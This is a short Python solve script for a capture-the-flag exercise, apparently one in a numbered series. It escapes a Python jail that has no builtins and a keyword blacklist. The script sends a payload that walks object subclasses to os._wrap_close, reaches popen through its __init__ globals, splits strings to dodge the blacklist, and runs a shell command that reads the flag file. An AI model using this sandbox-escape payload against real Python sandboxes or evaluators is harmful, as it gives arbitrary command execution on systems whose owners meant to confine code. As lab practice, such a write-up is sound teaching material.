"""06 Python jail: no builtins and a word blacklist. Reach `os.popen` through object subclasses instead."""
from common import Conn, step, show, done, find_flag

step("Probe: builtins are gone, blocked words are listed")
c = Conn(61006)
c.send("open('flag.txt')"); show("open(...)", c.rest().strip())
c = Conn(61006); c.send("len('x')"); show("len('x')", c.rest().strip())
step("Every object leads to `object`, whose subclasses include os._wrap_close; its __init__ globals are os's namespace")
payload = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_c'+'lo'+'se'][0]"
           ".__init__.__globals__['po'+'pen']('cat fl'+'ag.txt').read()")
show("payload", payload)
show("blocked words in payload", [w for w in ["import", "open", "exec", "eval", "os", "system", "flag"] if w in payload.lower()])
c = Conn(61006)
c.send(payload)
out = c.rest()
show("server", out.strip())
done(find_flag(out))
